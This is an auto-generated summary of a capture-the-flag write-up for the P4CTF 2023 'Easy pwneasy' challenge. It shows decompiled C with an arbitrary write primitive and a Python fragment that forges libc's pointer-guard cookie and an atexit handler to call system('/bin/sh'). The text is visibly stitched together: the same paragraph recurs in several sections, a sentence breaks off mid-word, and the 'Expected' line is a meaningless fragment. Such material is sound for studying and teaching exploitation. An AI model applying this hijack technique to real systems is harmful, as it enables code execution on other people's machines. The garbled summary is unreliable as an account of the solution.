# Easy pwneasy

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-98F7728A83F8AD09`
> Repository: justcatthefish/ctf-writeups
> Original path: 2023-06-21-p4ctf-finals/easy_pwneasy/README.md
> Source: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2023-06-21-p4ctf-finals/easy_pwneasy/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `decompilation`
**Platform:** 2023 06 21 P 4 CTF Finals
**Difficulty:** 

## Description

This is a challenge for the greatest warriors only. The key is endurence and pwning talent. Prove you have all of them! nc easy_pwneasy.zajebistyc.tf 8010 4aa5d7c4bee8b58703e65cb0276707d429658b1c709a1ecd012a9eea9ee4358a_easy_pwneasy.tar.gz 4.0K

## Concept

This challenge was a major time burner for no particular reason. The main function calls some init() disabling stdio buffering with [setvbuf(3)][setvbuf.3] and then calls a vulnerable function program() (these are [Ghidra][ghidra] disassemblies with minor tweaks):

## Objective

Reproduce the documented solution for Easy pwneasy and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Analysis
- Analysis (command 2)
- Possibilities

## Tools

netcat, strings, ghidra

## Phases

### analysis: Analysis

This challenge was a major time burner for no particular reason. The main function calls some init() disabling stdio buffering with [setvbuf(3)][setvbuf.3] and then calls a vulnerable function program() (these are [Ghidra][ghidra] disassemblies with minor tweaks):

```c
void program(void)
{
  char valbuf [32];
  char addrbuf [40];
  longlong val;
  longlong addr;
  int i;

  for (i = 0; i < 3; i = i + 1) {
    printf("give me address: ");
    read(0,addrbuf,0x20);
    addr = atoll(addrbuf);
    printf("give me value: ");
    read(0,valbuf,0x20);
    val = atoll(valbuf);
    set(addr,val);
    printf("OK %s = %s\n",addrbuf,valbuf);
  }
  return;
}
```

### analysis: Analysis (command 2)

This challenge was a major time burner for no particular reason. The main function calls some init() disabling stdio buffering with [setvbuf(3)][setvbuf.3] and then calls a vulnerable function program() (these are [Ghidra][ghidra] disassemblies with minor tweaks):

Documented artifact:
void set(longlong *addr,longlong val)
{
  if (addr != (longlong *)0x0) {
    *addr = val;
  }
  return;
}

### analysis: Possibilities

The binary has ASLR enabled, but only partial RELRO, which means we could theoretically write the address of libc's system to atoll@got.plt in the main binary if we knew its location, and then just make it atoll("/bin/sh"). But we don't know its location, so we can't. libc.so.6 also has partial RELRO only (not sure why though), but I overlooked it initially and wasted some 5 hours trying the wrong approach. I really like the technique of abusing [atexit(3)][atexit.3] registered handlers, so I tr

```py
win = libc.sym.system
cookie_location = libc_base - 0x2890
new_cookie = 0x1337  # or anything else
win = rol(win ^ new_cookie, 0x11, 64)
addr = libc.sym.initial + 0x18   # initial is an artificial symbol
info('want to write %#x @ %#x', win, addr)
rdwri(cookie_location, new_cookie)  # overwrite pointer cookie
rdwri(addr, win)
rdwri(addr + 8, addr_of_bin_sh)
```

**Expected:** returns, but this is not the case), and others treated a register containing 1 as a pointer.

## Source

- Repository: `justcatthefish/ctf-writeups`
- Path: `2023-06-21-p4ctf-finals/easy_pwneasy/README.md`
- Commit: `a4f88dd9865412f41b1981fa88e5893db01e20cc`
- URL: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2023-06-21-p4ctf-finals/easy_pwneasy/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
